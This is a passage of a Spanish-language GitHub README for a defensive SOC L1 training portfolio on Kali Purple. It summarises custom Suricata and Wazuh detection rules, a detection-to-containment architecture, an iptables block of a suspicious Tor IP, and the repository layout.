| **Suricata Engine** | Detect | ![Custom OK](https://img.shields.io/badge/Custom_OK-c5a3ff) | Detección perimetral `sid:1000001` hacia Tor malicioso |
| **Wazuh SIEM Rules** | Detect | ![Custom OK](https://img.shields.io/badge/Custom_OK-c5a3ff) | Regla `id:100100` sobre `incident_response.log` |
| **Custom Rules** | Detect | ![Validado](https://img.shields.io/badge/Validado-c5a3ff) | Ingeniería de detección personalizada |

### Evidencia de Análisis
<p align="center">
  <img src="./img/regla.custom.evidencia.jpg" width="85%" alt="Evidencia reglas custom Suricata y Wazuh" />
</p>

> **Validación:** Verificación de sintaxis de `custom_rules.rules` (`suricata -T`) y regla XML `wazuh_custom_rules.xml` (`id:100100`). Se ajustó la regla de Wazuh para evaluar el log en texto plano directamente mediante `<match>` y `<regex>` (evitando dependencias incorrectas de JSON o reglas FIM).

### Resultado
**Ingeniería de detección custom completada.** Lógica defensiva propia en capa de red (Suricata) y en SIEM (Wazuh) vinculada al flujo de `INC-2026-1023-01`.

</details>

<img width="800" height="4" alt="imagen" src="https://github.com/user-attachments/assets/573bb79d-ea66-44ed-a584-19021d21e696" />

<a id="m10"></a>
## Módulo 10: Consolidación, Repositorio y Portafolio SOC L1 [Completado]

<details>
<summary><b>Objetivo: Suite defensiva L1 cerrada - arquitectura Detect/Respond/Protect y trazabilidad completa del INC-2026-1023-01</b></summary>

### Descripción General
Cierre de los 9 módulos en Kali Purple. Documentación estandarizada bajo **NIST SP 800-61** con trazabilidad completa del mismo IoC (`185.220.101.5`): escenario SIEM en M6, enriquecimiento OSINT real en M7, contención automatizada en M8 y reglas custom en M9 (`sid:1000001` / `id:100100`).

### Arquitectura Defensiva Integrada
```text
[ Trafico / Red ] ---> [ Tshark / Tcpdump / Suricata ] ---> [ Deteccion Perimetral (sid:1000001) ]
                                                            |
                                                            v
[ Servidor / Host ] --> [ auth.log / Firewall / incident_response.log ] --> [ Wazuh SIEM (5712/5763 / id 100100) ]
                                                            |
                                                            v
[ Enriquecimiento ] -> [ Threat Intel dig -x / OSINT AbuseIPDB ] -> [ SOAR L1 containment.py ]
                                                            |
                                                            v
[ Contencion L1 ] ---> [ Iptables -I INPUT 1 DROP 185.220.101.5 ] -> [ Log Auditoria (incident_response.log) ]
```

### Matriz Global de Competencias Demostradas
| Dominio NIST | Herramientas | Módulos | Resultado Operativo |
| :--- | :--- | :--- | :--- |
| **Detect** | Tshark, Tcpdump, Sigma, Wazuh, Suricata | M1, M2, M3, M6, M9 | Captura `.pcap`, regla Sigma a grep, queries DQL (`5712/5763/5715`), firmas custom (`sid:1000001`, `id:100100`) |
| **Respond** | Volatility 3, Python SOAR, dig, OSINT | M1, M4, M5, M7, M8 | Triage L1 (3 tickets), playbook SSH, enriquecimiento real de `185.220.101.5`, automatización `containment.py` |
| **Protect** | UFW, Iptables | M1, M8 | Contención prioritaria `iptables -I INPUT 1 -s <IP> -j DROP` con validación y log auditable |

### Estructura del Repositorio
```text
./img/
  banner_kali.jpg
  tshark-evidencia.jpg
  tcpdump.evidencia.jpg
  evidencia-sigma.jpg
  evidencia-python.png
  evidencia.osint.jpg
  evidencia.iptables.jpg
  regla.custom.evidencia.jpg
./Modulo5/
  prueba_log.txt
  soar_l1_responder.py
./Modulo8/
  containment.py
  incident_response.log
```

### Resultado
**Portafolio SOC L1 completado.** Repositorio auditado, consistente y listo para evaluación técnica L1. Siguiente paso: repositorio activo enfocado en casos prácticos defensivos (BTLO, Windows/Sysmon y análisis real de PCAPs).

</details>

<img width="800" height="4" alt="linea morada" src="https://github.com/user-attachments/assets/8fdeffe5-92cb-4ef1-a331-e62068dfcc83" />
